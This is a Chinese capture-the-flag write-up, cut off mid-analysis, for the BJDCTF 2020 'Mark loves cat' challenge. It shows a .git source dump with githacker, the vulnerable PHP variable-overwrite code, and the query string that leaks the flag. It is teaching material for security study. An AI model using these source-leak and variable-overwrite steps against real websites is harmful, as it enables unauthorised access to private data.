# Writeup 4 [BJDCTF2020] Mark loves cat



## 一、题目信息

- **题目名称**：Mark loves cat
- **比赛**：BJDCTF 2020
- **考点**：Git 源码泄露、PHP 变量覆盖漏洞
- **靶机地址**：`http://e6eef9aa-228c-4165-9281-67b29bd43b8e.node5.buuoj.cn:81/`

---

## 二、信息收集

### 2.1 访问首页

访问首页，看到一个个人简历风格的静态页面，没有任何交互功能。

### 2.2 发现 Git 泄露

尝试访问 `/.git/` 目录：

```
http://e6eef9aa-228c-4165-9281-67b29bd43b8e.node5.buuoj.cn:81/.git/
```

返回：

```
403 Forbidden
nginx/1.16.1
```

 说明：目录存在，但不允许列目录。

### 2.3 下载源码

使用 GitHacker 下载完整源码：

```bash
githacker --url http://e6eef9aa-228c-4165-9281-67b29bd43b8e.node5.buuoj.cn:81/.git/ --output-folder ./source
```

虽然下载过程中报错，但是，得到两个关键文件：

- `flag.php` - 包含 flag 变量
- `index.php` - 主程序逻辑

---

## 三、源码分析

### 3.1 flag.php

```php
<?php

$flag = file_get_contents('/flag');
```

非常简单：从 `/flag` 文件读取内容并赋值给 `$flag` 变量。

### 3.2 index.php

```php+HTML
<!DOCTYPE html>
<html lang="zxx">
<head>
<meta charset="utf-8">
<meta http-equiv="X-UA-Compatible" content="IE=edge">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Home</title>
<!--bootstrap Css-->
<link href="assets/css/bootstrap.min.css" rel="stylesheet">
<!--ico font Css-->
<link href="assets/css/font-awesome.min.css" rel="stylesheet">
<!-- magnific-popup Css-->
<link href="assets/css/magnific-popup.css" rel="stylesheet">
<!--lineProgressbar Css-->
<link href="assets/css/jquery.lineProgressbar.css" rel="stylesheet">
<!--owl.carousel Css-->
<link href="assets/css/owl.carousel.css" rel="stylesheet">
<!--Slick Nav Css-->
<link href="assets/css/slicknav.min.css" rel="stylesheet">
<!--Animate Css-->
<link href="assets/css/animate.css" rel="stylesheet">
<!--Style Css-->
<link href="assets/css/style.css" rel="stylesheet">
<!--Responsive Css-->
<link href="assets/css/responsive.css" rel="stylesheet">
</head>
<body>
 <!--nav section start-->
<nav class="nav-area">
        <div class="container">
                <div class="row">
                        <div class="col-md-2">
                                <a href="#" class="logo"><img src="assets/img/logo.png" alt="logo image"></a>
                        </div>
                        <div class="col-md-10">
                                <ul id="main-menu">
                                        <li><a href="#home">Home</a></li>
                                        <li><a href="#about">About</a></li>
                                        <li><a href="#resume">Resume</a></li>
                                        <li><a href="#service">Service</a></li>
                                        <li><a href="#work">Work</a></li>
                                        <li><a href="#clients-section">Testimonial</a></li>
                                        <li><a href="#blog">Blog</a></li>
                                        <li><a href="#contact">Contact</a></li>
                                </ul>
                        </div>
                </div>
        </div>
</nav>
   <!--nav section end-->
  <!--header section start-->
   <header class="header-area header-bg" id="home">
                <div class="header-inner">
                                <span>Welcome</span>
                                <h1>I Am Mark Stev</h1>
                                <h6>Web Developer , web designer</h6>
                                <div class="scroll-down">
                                        <span></span>
                                </div>
                </div>
   </header>
     <!--header section end-->
     <!--about section start-->
     <section class="about-area" id="about">
        <div class="container">
                <div class="row">
                        <div class="col-md-6">
                                <img src="assets/img/profile-pic.jpg" alt="profile picture">
                        </div>
                        <div class="col-md-6">
                                <div class="section-title inner">
                                                <h2>About Me</h2>
                                                <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. Voluptatem quas error modi quaerat sequi, debitis!</p>
                                        </div>
                                <ul>
                                        <li><strong>Full Name :</strong> Mark Stev</li>
                                        <li><strong>Age :</strong> 23</li>
                                        <li><strong>Address :</strong> Berlin, Germany</li>
                                        <li><strong>Email :</strong> mark@example.com</li>
                                        <li><strong>Phone :</strong> +111 222 333</li>
                                        <li><strong>Skype :</strong> Mark-333</li>
                                        <li><strong>Job :</strong>  Grapich Designer</li>
                                        <li><strong>Freelancer :</strong> available</li>
                                </ul>
                                <a href="#" class="boxed-btn">Hire</a>
                                <a href="#" class="boxed-btn">My work</a>
                        </div>
                </div>
        </div>
     </section>
     <!--about section end-->
     <!--skill section start-->
     <section class="skill-section">
        <div class="container">
                        <div class="row">
                        <div class="col-md-6 col-md-offset-3 text-center">
                                <div class="section-title main">
                                                <h2>My Skill</h2>
                                                <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. Voluptatem quas error modi quaerat sequi, debitis!</p>
                                        </div>
                        </div>
                </div>
                <div class="row text-center">
                        <div class="col-md-3 col-sm-6">
                                <div id="circle-1"></div>
                                <h4 class="text-uppercase">Photoshop</h4>
                        </div>
                        <div class="col-md-3 col-sm-6">
                                <div id="circle-2"></div>
                                <h4 class="text-uppercase">Illustrator</h4>
                        </div>
                        <div class="col-md-3 col-sm-6">
                                <div id="circle-3"></div>
                                <h4 class="text-uppercase">Html</h4>
                        </div>
                        <div class="col-md-3 col-sm-6">
                                <div id="circle-4"></div>
                                <h4 class="text-uppercase">Css</h4>
                        </div>
                </div>
        </div>
     </section>
     <!--skill section end-->
     <!-- resome section start -->
     <section class="resome-area" id="resume">
        <div class="container">
                <div class="row">
                        <div class="col-md-6 col-md-offset-3 text-center">
                                <div class="section-title main">
                                                <h2>Education &amp; Experience</h2>
                                                <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. Voluptatem quas error modi quaerat sequi, debitis!</p>
                                        </div>
                        </div>
                </div>
                <div class="row">
                        <div class="col-md-6 col-sm-12">
                                <div class="education-details">
                                        <div class="icon">
                                                <i class="fa fa-briefcase"></i>
                                        </div>
                                        <div class="single-education-list">
                                                <h4>MERIN LAND COLLEGE</h4>
                                                <span class="duration">2012 - 2014</span>
                                                <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. Vitae, consectetur.</p>
                                        </div>
                                        <div class="single-education-list">
                                                <h4>MERIN LAND COLLEGE</h4>
                                                <span class="duration">2012 - 2014</span>
                                                <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. Vitae, consectetur.</p>
                                        </div>
                                        <div class="single-education-list">
                                                <h4>MERIN LAND COLLEGE</h4>
                                                <span class="duration">2012 - 2014</span>
                                                <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. Vitae, consectetur.</p>
                                        </div>
                                </div>
                        </div>
                        <div class="col-md-6 col-sm-12">
                                <div class="working-details">
                                        <div class="icon">
                                                <i class="fa fa-book"></i>
                                        </div>
                                        <div class="single-education-list">
                                                <h4>MERIN LAND COLLEGE</h4>
                                                <span class="duration">2012 - 2014</span>
                                                <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. Vitae, consectetur.</p>
                                        </div>
                                        <div class="single-education-list">
                                                <h4>MERIN LAND COLLEGE</h4>
                                                <span class="duration">2012 - 2014</span>
                                                <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. Vitae, consectetur.</p>
                                        </div>
                                        <div class="single-education-list">
                                                <h4>MERIN LAND COLLEGE</h4>
                                                <span class="duration">2012 - 2014</span>
                                                <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. Vitae, consectetur.</p>
                                        </div>
                                </div>
                        </div>
                        <div class="col-md-12 text-center">
                                <a href="#" class="boxed-btn">Download Resome</a>
                        </div>
                </div>
        </div>
     </section>
     <!-- resome section end -->
        <!--service section start-->
        <section class="service-section" id="service">
                <div class="container">
                        <div class="row">
                        <div class="col-md-6 col-md-offset-3 text-center">
                                <div class="section-title main">
                                                <h2>My Daily Service</h2>
                                                <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. Voluptatem quas error modi quaerat sequi, debitis!</p>
                                        </div>
                        </div>
                </div>
                        <div class="service-inner">
                                <div class="row">
                                        <div class="col-md-4 col-sm-6">
                                                <div class="single-service-box">
                                                        <div class="icon">
                                                                <img src="assets/img/service-1.png" alt="service icon">
                                                        </div>
                                                        <h4>Design</h4>
                                                        <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. At, nisi?</p>
                                                </div>
                                        </div>
                                        <div class="col-md-4 col-sm-6">
                                                <div class="single-service-box">
                                                        <div class="icon">
                                                                <img src="assets/img/service-2.png" alt="service icon">
                                                        </div>
                                                        <h4>DEVELOPMENT</h4>
                                                        <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. At, nisi?</p>
                                                </div>
                                        </div>
                                        <div class="col-md-4 col-sm-6">
                                                <div class="single-service-box">
                                                        <div class="icon">
                                                                <img src="assets/img/service-3.png" alt="service icon">
                                                        </div>
                                                        <h4>BRANDING</h4>
                                                        <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. At, nisi?</p>
                                                </div>
                                        </div>
                                        <div class="col-md-4 col-sm-6">
                                                <div class="single-service-box">
                                                        <div class="icon">
                                                                <img src="assets/img/service-4.png" alt="service icon">
                                                        </div>
                                                        <h4>MARKETING</h4>
                                                        <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. At, nisi?</p>
                                                </div>
                                        </div>
                                        <div class="col-md-4 col-sm-6">
                                                <div class="single-service-box">
                                                        <div class="icon">
                                                                <img src="assets/img/service-5.png" alt="service icon">
                                                        </div>
                                                        <h4>SUPPORT</h4>
                                                        <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. At, nisi?</p>
                                                </div>
                                        </div>
                                        <div class="col-md-4 col-sm-6">
                                                <div class="single-service-box">
                                                        <div class="icon">
                                                                <img src="assets/img/service-6.png" alt="service icon">
                                                        </div>
                                                        <h4>CONSULTING</h4>
                                                        <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. At, nisi?</p>
                                                </div>
                                        </div>
                                </div>
                        </div>
                </div>
        </section>
        <!--service section end-->
    <!--my team section start-->
    <section class="team-area">
        <div class="container">
                <div class="row">
                        <div class="col-md-6 col-md-offset-3 text-center">
                                <div class="section-title main">
                                                <h2>My Team Members</h2>
                                                <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. Voluptatem quas error modi quaerat sequi, debitis!</p>
                                        </div>
                        </div>
                </div>
            <div class="row">
                <div class="col-md-3 col-sm-6">
                    <div class="single-team-box">
                            <div class="team-member-thumb">
                                <img src="assets/img/team-1.png" alt=" team member picture">
                            </div>
                            <div class="content">
                                <h4>Jhon Doue</h4>
                                <span class="prosition">Web Designer</span>
                                <ul class="social-links">
                                    <li><a href="#"><i class="fa fa-facebook"></i></a></li>
                                    <li><a href="#"><i class="fa fa-google-plus"></i></a></li>
                                    <li><a href="#"><i class="fa fa-linkedin"></i></a></li>
                                    <li><a href="#"><i class="fa fa-twitter"></i></a></li>
                                </ul>
                            </div></div>
                    </div>
                    <div class="col-md-3 col-sm-6">
                        <div class="single-team-box">
                            <div class="team-member-thumb">
                                <img src="assets/img/team-2.png" alt=" team member picture">
                            </div>
                            <div class="content">
                                <h4>Jhon Doue</h4>
                                <span class="prosition">Web Designer</span>
                                <ul class="social-links">
                                    <li><a href="#"><i class="fa fa-facebook"></i></a></li>
                                    <li><a href="#"><i class="fa fa-google-plus"></i></a></li>
                                    <li><a href="#"><i class="fa fa-linkedin"></i></a></li>
                                    <li><a href="#"><i class="fa fa-twitter"></i></a></li>
                                </ul>
                            </div>
                        </div>
                    </div>
                    <div class="col-md-3 col-sm-6">
                        <div class="single-team-box">
                            <div class="team-member-thumb">
                                <img src="assets/img/team-4.png" alt=" team member picture">
                            </div>
                            <div class="content">
                                <h4>Jhon Doue</h4>
                                <span class="prosition">Web Designer</span>
                                <ul class="social-links">
                                    <li><a href="#"><i class="fa fa-facebook"></i></a></li>
                                    <li><a href="#"><i class="fa fa-google-plus"></i></a></li>
                                    <li><a href="#"><i class="fa fa-linkedin"></i></a></li>
                                    <li><a href="#"><i class="fa fa-twitter"></i></a></li>
                                </ul>
                            </div>
                        </div>
                    </div>
                    <div class="col-md-3 col-sm-6">
                        <div class="single-team-box">
                            <div class="team-member-thumb">
                                <img src="assets/img/team-3.png" alt=" team member picture">
                            </div>
                            <div class="content">
                                <h4>Jhon Doue</h4>
                                <span class="prosition">Web Designer</span>
                                <ul class="social-links">
                                    <li><a href="#"><i class="fa fa-facebook"></i></a></li>
                                    <li><a href="#"><i class="fa fa-google-plus"></i></a></li>
                                    <li><a href="#"><i class="fa fa-linkedin"></i></a></li>
                                    <li><a href="#"><i class="fa fa-twitter"></i></a></li>
                                </ul>
                            </div>
                        </div>
                    </div>
            </div>
        </div>
    </section>
    <!--my team section end-->
     <div class="counter-section"> <!-- counter section start -->
                <div class="container">
                            <div class="row">
                                        <div class="col-md-12 text-center text-uppercase">
                                                <ul>
                                                        <li>
                                                                <div class="single-counter-item">
                                                                        <div class="icon">
                                                                                <img src="assets/img/project.png" alt="project done image">
                                                                        </div>
                                                                        <span class="counter-number">
                                                                                2350
                                                                        </span>
                                                                        <h4>Project Done</h4>
                                                                </div>
                                                        </li>
                                                        <li>
                                                                <div class="single-counter-item">
                                                                        <div class="icon">
                                                                                <img src="assets/img/like.png" alt="like image">
                                                                        </div>
                                                                        <span class="counter-number">
                                                                                2350
                                                                        </span>
                                                                        <h4>Happy Clients</h4>
                                                                </div>
                                                        </li>
                                                        <li>
                                                                <div class="single-counter-item">
                                                                        <div class="icon">
                                                                                <img src="assets/img/coffe-cup.png" alt=" coffe cup">
                                                                        </div>
                                                                        <span class="counter-number">
                                                                                2350
                                                                        </span>
                                                                        <h4>Cups Of Coffee</h4>
                                                                </div>
                                                        </li>
                                                        <li>
                                                                <div class="single-counter-item">
                                                                        <div class="icon">
                                                                                <img src="assets/img/photo-taken.png" alt="">
                                                                        </div>
                                                                        <span class="counter-number">
                                                                                2350
                                                                        </span>
                                                                        <h4>Photos Taken</h4>
                                                                </div>
                                                        </li>
                                                </ul>
                                        </div>
                                </div>
                </div>
     </div><!-- counter section end -->
     <!--portfolio section start-->
     <section class="portfolio-area" id="work">
        <div class="container">
                <div class="row">
                        <div class="col-md-6 col-md-offset-3 text-center">
                                <div class="section-title main">
                                                <h2>Some Of My Work</h2>
                                                <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. Voluptatem quas error modi quaerat sequi, debitis!</p>
                                        </div>
                        </div>
                </div>
                <div class="row">
                        <div class="col-md-12 text-center">
                                <ul class="porfolio-menu">
                                        <li data-filter="*" class="active">All</li>
                                        <li data-filter=".design">Web Design</li>
                                        <li data-filter=".development">Web Development</li>
                                        <li data-filter=".photography">Photography</li>
                                </ul>
                        </div>
                        <div class="col-md-12 text-center">
                                <div class="portolio-masonary">
                                        <div class="single-porfolio-item grid-size design">
                                                <div class="img-thumb">
                                                <img src="assets/img/portfolio-1.jpg" alt=" portfolio image ">
                                                        <div class="hover">
                                                                <div class="icon">
                                                                        <a href="assets/img/portfolio-1.jpg" class="image-popup" title="Portfolio image">
                                                                                <i class="fa fa-search-plus" aria-hidden="true"></i>
                                                                        </a>
                                                                </div>
                                                                <div class="icon">
                                                                        <i class="fa fa-link" aria-hidden="true"></i>
                                                                </div>
                                                        </div>
                                                </div>
                                        </div>
                                        <div class="single-porfolio-item grid-size design">
                                                <div class="img-thumb">
                                                <img src="assets/img/portfolio-2.jpg" alt=" portfolio image ">
                                                        <div class="hover">
                                                                <div class="icon">
                                                                        <a href="assets/img/portfolio-2.jpg" class="image-popup" title="Portfolio image">
                                                                                <i class="fa fa-search-plus" aria-hidden="true"></i>
                                                                        </a>
                                                                </div>
                                                                <div class="icon">
                                                                        <i class="fa fa-link" aria-hidden="true"></i>
                                                                </div>
                                                        </div>
                                                </div>
                                        </div>
                                        <div class="single-porfolio-item grid-size development">
                                                <div class="img-thumb">
                                                <img src="assets/img/portfolio-3.jpg" alt=" portfolio image ">
                                                        <div class="hover">
                                                                <div class="icon">
                                                                        <a href="assets/img/portfolio-3.jpg" class="image-popup" title="Portfolio image">
                                                                                <i class="fa fa-search-plus" aria-hidden="true"></i>
                                                                        </a>
                                                                </div>
                                                                <div class="icon">
                                                                        <i class="fa fa-link" aria-hidden="true"></i>
                                                                </div>
                                                        </div>
                                                </div>
                                        </div>
                                        <div class="single-porfolio-item grid-size development ">
                                                <div class="img-thumb">
                                                <img src="assets/img/portfolio-4.jpg" alt=" portfolio image ">
                                                        <div class="hover">
                                                                <div class="icon">
                                                                        <a href="assets/img/portfolio-4.jpg" class="image-popup" title="Portfolio image">
                                                                                <i class="fa fa-search-plus" aria-hidden="true"></i>
                                                                        </a>
                                                                </div>
                                                                <div class="icon">
                                                                        <i class="fa fa-link" aria-hidden="true"></i>
                                                                </div>
                                                        </div>
                                                </div>
                                        </div>
                                        <div class="single-porfolio-item grid-size photography">
                                                <div class="img-thumb">
                                                <img src="assets/img/portfolio-5.jpg" alt=" portfolio image ">
                                                        <div class="hover">
                                                                <div class="icon">
                                                                        <a href="assets/img/portfolio-5.jpg" class="image-popup" title="Portfolio image">
                                                                                <i class="fa fa-search-plus" aria-hidden="true"></i>
                                                                        </a>
                                                                </div>
                                                                <div class="icon">
                                                                        <i class="fa fa-link" aria-hidden="true"></i>
                                                                </div>
                                                        </div>
                                                </div>
                                        </div>
                                        <div class="single-porfolio-item grid-size photography">
                                                <div class="img-thumb">
                                                <img src="assets/img/portfolio-6.jpg" alt=" portfolio image ">
                                                        <div class="hover">
                                                                <div class="icon">
                                                                        <a href="assets/img/portfolio-5.jpg" class="image-popup" title="Portfolio image">
                                                                                <i class="fa fa-search-plus" aria-hidden="true"></i>
                                                                        </a>
                                                                </div>
                                                                <div class="icon">
                                                                        <i class="fa fa-link" aria-hidden="true"></i>
                                                                </div>
                                                        </div>
                                                </div>
                                        </div>
                                </div>
                        </div>
                </div>
        </div>
     </section>
     <!--portfolio section end-->
     <!-- testimonial section start-->
     <div class="testimonial-section" id="clients-section">
                <div class="container">
                        <div class="row">
                        <div class="col-md-6 col-md-offset-3 text-center">
                                <div class="section-title main">
                                                <h2>My Clients Says</h2>
                                                <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. Voluptatem quas error modi quaerat sequi, debitis!</p>
                                        </div>
                        </div>
                </div>
                        <div class="row">
                                <div class="col-md-12">
                                        <div id="testimonial-slider">
                                                <div class="testimonial">
                                                        <div class="testimonial-content">
                                                                <div class="testimonial-icon">
                                                                        <i class="fa fa-quote-left"></i>
                                                                </div>
                                                                <p class="description">
                                                                        Lorem ipsum dolor sit amet, consectetur adipiscing elit. Praesent bibendum dolor sit amet eros imperdiet, sit amet hendrerit nisi vehicula.
                                                                </p>
                                                        </div>
                                                        <div class="clients-thumb">
                                                                <img src="assets/img/clients-1.jpg" alt="clients picture">
                                                        </div>
                                                        <h3 class="title">Sara smith</h3>
                                                        <span class="post">Seo Expert</span>
                                                </div>
                                                <div class="testimonial">
                                                        <div class="testimonial-content">
                                                                <div class="testimonial-icon">
                                                                        <i class="fa fa-quote-left"></i>
                                                                </div>
                                                                <p class="description">
                                                                        Lorem ipsum dolor sit amet, consectetur adipiscing elit. Praesent bibendum dolor sit amet eros imperdiet, sit amet hendrerit nisi vehicula.
                                                                </p>
                                                        </div>
                                                        <div class="clients-thumb">
                                                                <img src="assets/img/clients-3.jpg" alt="clients picture">
                                                        </div>
                                                        <h3 class="title">williamson</h3>
                                                        <span class="post">Web Designer</span>
                                                </div>
                                                <div class="testimonial">
                                                        <div class="testimonial-content">
                                                                <div class="testimonial-icon">
                                                                        <i class="fa fa-quote-left"></i>
                                                                </div>
                                                                <p class="description">
                                                                        Lorem ipsum dolor sit amet, consectetur adipiscing elit. Praesent bibendum dolor sit amet eros imperdiet, sit amet hendrerit nisi vehicula.
                                                                </p>
                                                        </div>
                                                        <div class="clients-thumb">
                                                                <img src="assets/img/clients-4.jpg" alt="clients picture">
                                                        </div>
                                                        <h3 class="title">Kristina </h3>
                                                        <span class="post">Web Developer</span>
                                                </div>
                                        </div>
                                </div>
                        </div>
                </div>
        </div>
     <!-- testimonial section end-->
     <!-- blog section start-->
     <section class="blog-area" id="blog">
        <div class="container">
                <div class="row">
                        <div class="col-md-6 col-md-offset-3 text-center">
                                <div class="section-title main">
                                                <h2>My Blog</h2>
                                                <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. Voluptatem quas error modi quaerat sequi, debitis!</p>
                                        </div>
                        </div>
                </div>
                <div class="row">
                        <div class="col-md-4 col-sm-6">
                                <div class="single-blog-post">
                                        <div class="post-thumb">
                                                <img src="assets/img/blog-1.jpg" alt=" blog image">
                                        </div>
                                        <h4>STANdard POST WITH IMAGE</h4>
                                        <ul class="post-meta">
                                                <li><i class="fa fa-clock-o"></i> 05 Jan 2018</li>
                                                <li><i class="fa fa-user"></i> By <a href="#">Admin</a></li>
                                                <li><i class="fa fa-comments"></i> 27</li>
                                        </ul>
                                        <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. Labore, excepturi modi eius a vel accusamus!</p>
                                        <a href="#" class="boxed-btn">Read More</a>
                                </div>
                        </div>
                        <div class="col-md-4 col-sm-6">
                                <div class="single-blog-post">
                                        <div class="post-thumb">
                                                <img src="assets/img/blog-2.jpg" alt=" blog image">
                                        </div>
                                        <h4>STANdard POST WITH IMAGE</h4>
                                        <ul class="post-meta">
                                                <li><i class="fa fa-clock-o"></i> 05 Jan 2018</li>
                                                <li><i class="fa fa-user"></i> By <a href="#">Admin</a></li>
                                                <li><i class="fa fa-comments"></i> 27</li>
                                        </ul>
                                        <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. Labore, excepturi modi eius a vel accusamus!</p>
                                        <a href="#" class="boxed-btn">Read More</a>
                                </div>
                        </div>
                        <div class="col-md-4 col-sm-6">
                                <div class="single-blog-post">
                                        <div class="post-thumb">
                                                <img src="assets/img/blog-3.jpg" alt=" blog image">
                                        </div>
                                        <h4>STANdard POST WITH IMAGE</h4>
                                        <ul class="post-meta">
                                                <li><i class="fa fa-clock-o"></i> 05 Jan 2018</li>
                                                <li><i class="fa fa-user"></i> By <a href="#">Admin</a></li>
                                                <li><i class="fa fa-comments"></i> 27</li>
                                        </ul>
                                        <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. Labore, excepturi modi eius a vel accusamus!</p>
                                        <a href="#" class="boxed-btn">Read More</a>
                                </div>
                        </div>
                </div>
        </div>
     </section>
     <!-- blog section end-->
     <!--contact section start-->
     <section class="contact-area" id="contact">
                 <div class="container">
                        <div class="row">
                        <div class="col-md-6 col-md-offset-3 text-center">
                                        <div class="section-title main">
                                                        <h2>Contact Me</h2>
                                                        <p>Lorem ipsum dolor sit amet, consectetur adipisicing elit. Voluptatem quas error modi quaerat sequi, debitis!</p>
                                        </div>
                        </div>
                </div>
                <div class="row">
                        <div class="col-md-4 col-sm-12">
                                <div class="single-contact-box">
                                        <div class="icon">
                                                <img src="assets/img/contact-icon-2.png" alt="contact icon">
                                        </div>
                                        <h4>Email</h4>
                                        <p>contact@mark.com</p>
                                </div>
                                <div class="single-contact-box">
                                        <div class="icon">
                                                <img src="assets/img/contact-icon-1.png" alt="contact icon">
                                        </div>
                                        <h4>Location</h4>
                                        <p>3481 Melrose Place, Los Angeles</p>
                                </div>
                                <div class="single-contact-box">
                                        <div class="icon">
                                                <img src="assets/img/contact-icon-3.png" alt="contact icon">
                                        </div>
                                        <h4>Phone</h4>
                                        <p>+ 000-111-222</p>
                                </div>
                        </div>
                        <div class="col-md-8 col-sm-12">
                                <div class="contact-form-wrapper">
                                        <form action="index.html">
                                                <div class="row">
                                                        <div class="col-md-6 col-sm-12">
                                                                <input type="text" placeholder="Enter Name">
                                                        </div>
                                                        <div class="col-md-6 col-sm-12">
                                                                <input type="email" placeholder="Enter Email">
                                                        </div>
                                                        <div class="col-md-12">
                                                                <input type="text" placeholder="Enter Sujbect">
                                                                <textarea name="message" id="message" cols="30" rows="10" placeholder="Meassage"></textarea>
                                                                <input type="submit" value="Send Message" class="boxed-btn">
                                                        </div>
                                                </div>
                                        </form>
                                </div>
                        </div>
                </div>
                 </div>
     </section>
     <!--contact section end-->
     <!--footer area start-->
     <footer class="footer-area">
        <div class="container">
                <div class="row">
                        <div class="col-md-6 col-md-offset-3 text-center">
                                <ul class="social-area">
                                        <li><a href="#"><i class="fa fa-facebook"></i></a></li>
                                        <li><a href="#"><i class="fa fa-twitter"></i></a></li>
                                        <li><a href="#"><i class="fa fa-instagram"></i></a></li>
                                        <li><a href="#"><i class="fa fa-linkedin"></i></a></li>
                                        <li><a href="#"><i class="fa fa-google-plus"></i></a></li>
                                        <li><a href="#"><i class="fa fa-dribbble"></i></a></li>
                                </ul>
                        </div>
                </div>
        </div>
     </footer>
     <!--footer area end-->
     <!--prealoader start-->
     <div class="preloader">
        <div class="preloader-inner">
                <div class="cssload-box-loading"></div>
        </div>
     </div>
     <!--prealoader end-->
     <!--go to top start-->
        <span class="go-top"><i class="fa fa-angle-double-up"></i></span>
    <!--go to top end-->
    <!--jquery script load-->
    <script src="assets/js/jquery.js"></script>
    <!--Isotope script load-->
    <script src="assets/js/isotope.pkgd.js"></script>
    <!-- magnific popup script load-->
    <script src="assets/js/jquery.magnific-popup.js"></script>
    <!--way point script load-->
    <script src="assets/js/waypoints.min.js"></script>
    <!--line progress bar script load-->
    <script src="assets/js/circle-progress.min.js"></script>
    <!-- counter up script load-->
    <script src="assets/js/typed.js"></script>
    <!-- typed script load-->
    <script src="assets/js/jquery.counterup.min.js"></script>
    <!--Owl carousel script load-->
    <script src="assets/js/owl.carousel.min.js"></script>
    <!--Image load script -->
    <script src="assets/js/imagesloaded.pkgd.js"></script>
    <!--Bootstrap v3 script load here-->
    <script src="assets/js/bootstrap.min.js"></script>
    <!--Slick Nav Js File Load-->
    <script src="assets/js/jquery.slicknav.min.js"></script>
    <!--Wow Js File Load-->
    <script src="assets/js/wow.min.js"></script>
    <!--Wow Js File Load-->
    <script src="assets/js/scrollspy.js"></script>
    <!--Main js file load-->
    <script src="assets/js/main.js"></script>
</body>
</html>

<?php

include 'flag.php';

$yds = "dog";
$is = "cat";
$handsome = 'yds';

foreach($_POST as $x => $y){
    $$x = $y;
}

foreach($_GET as $x => $y){
    $$x = $$y;
}

foreach($_GET as $x => $y){
    if($_GET['flag'] === $x && $x !== 'flag'){
        exit($handsome);
    }
}

if(!isset($_GET['flag']) && !isset($_POST['flag'])){
    exit($yds);
}

if($_POST['flag'] === 'flag'  || $_GET['flag'] === 'flag'){
    exit($is);
}



echo "the flag is: ".$flag;
```

篇幅很长，其中的核心代码如下：

```php
<?php

include 'flag.php';

$yds = "dog";
$is = "cat";
$handsome = 'yds';

foreach($_POST as $x => $y){
    $$x = $y;
}

foreach($_GET as $x => $y){
    $$x = $$y;
}

foreach($_GET as $x => $y){
    if($_GET['flag'] === $x && $x !== 'flag'){
        exit($handsome);
    }
}

if(!isset($_GET['flag']) && !isset($_POST['flag'])){
    exit($yds);
}

if($_POST['flag'] === 'flag'  || $_GET['flag'] === 'flag'){
    exit($is);
}



echo "the flag is: ".$flag;
```



---

## 四、PHP 变量覆盖详解

### 4.1 什么是变量覆盖？

变量覆盖是指攻击者可以通过外部输入，修改程序中原本定义的变量值。

PHP 中的 `$$` 语法称为**可变变量**（Variable Variable），允许动态创建或访问变量名。

### 4.2 可变变量基础

```php
<?php
$name = "hello";
$$name = "world";  // 等同于 $hello = "world"

echo $hello;  // 输出 "world"
echo $$name;  // 输出 "world"
?>
```

**执行过程**：

1. `$name` 的值是 `"hello"`
2. `$$name` 变成 `$hello`
3. 赋值 `$hello = "world"`

### 4.3 本题中的变量覆盖

```php
foreach($_GET as $x => $y){
    $$x = $$y;
}
```

假设 GET 请求为：`?a=b`

遍历过程：

- `$x = "a"`, `$y = "b"`
- 执行 `$$x = $$y` → `$a = $b`

**这就是变量覆盖**：通过 URL 参数，我们可以让任意变量等于另一个变量的值。

### 4.4 变量覆盖的常见场景

| 代码模式                               | 危险程度 | 说明               |
| -------------------------------------- | -------- | ------------------ |
| `foreach($_GET as $k=>$v){ $$k=$v; }`  | 🔴 高危   | 完全覆盖任意变量   |
| `foreach($_GET as $k=>$v){ $$k=$$v; }` | 🔴 高危   | 间接赋值，更隐蔽   |
| `extract($_GET)`                       | 🔴 高危   | 函数形式的变量覆盖 |
| `parse_str($str)`                      | 🟡 中危   | 解析字符串为变量   |

### 4.5 变量覆盖的危害

```php
// 正常代码
$is_admin = false;
if ($_POST['password'] == $admin_password) {
    $is_admin = true;
}

// 攻击者发送 ?is_admin=1
// 变量覆盖后：$is_admin = 1，绕过权限检查
```

---

## 五、漏洞利用分析

### 5.1 目标

我们需要输出 `$flag` 的值。

代码中输出 `$flag` 只有一条路径：

```php
echo "the flag is: ".$flag;
```

但要执行到这行，必须绕过前面的三个 `exit()`：

| 条件  | 触发方式                                                    | 输出                      |
| :---: | ----------------------------------------------------------- | ------------------------- |
| 条件1 | `$_GET['flag']` 的值等于某个参数名，且该参数名不是 `'flag'` | `exit($handsome)`         |
| 条件2 | GET 和 POST 都没有 `flag` 参数                              | `exit($yds)` → 输出 "dog" |
| 条件3 | `$_GET['flag'] === 'flag'` 或 `$_POST['flag'] === 'flag'`   | `exit($is)` → 输出 "cat"  |

如果不想触发这三个 exit，理论上可以走正常输出。但题目设计就是要利用条件1来输出 flag。

### 5.2 关键观察

条件1 输出的是 `$handsome`，而 `$handsome` 初始值是字符串 `"yds"`。

**但是**：变量覆盖发生在条件判断**之前**！也就是说，我们可以在条件1执行前，修改 `$handsome` 的值。

### 5.3 覆盖 $handsome

GET 参数 `?handsome=flag` 会执行：

```php
$$x = $$y  →  $handsome = $flag
```

这样 `$handsome` 就不再是 `"yds"`，而是 `$flag` 的内容！

### 5.4 触发条件1

条件1 要求：

```
$_GET['flag'] === $x && $x !== 'flag'
```

- `$_GET['flag']`：URL 中 `flag` 参数的值
- `$x`：当前遍历的参数名
- 需要这两个值相等，且 `$x` 不是 `'flag'`

例如：`?flag=handsome&handsome=flag`

遍历到参数 `handsome` 时：

- `$x = "handsome"`
- `$_GET['flag'] = "handsome"`
- `"handsome" === "handsome"` ✅
- `"handsome" !== "flag"` ✅

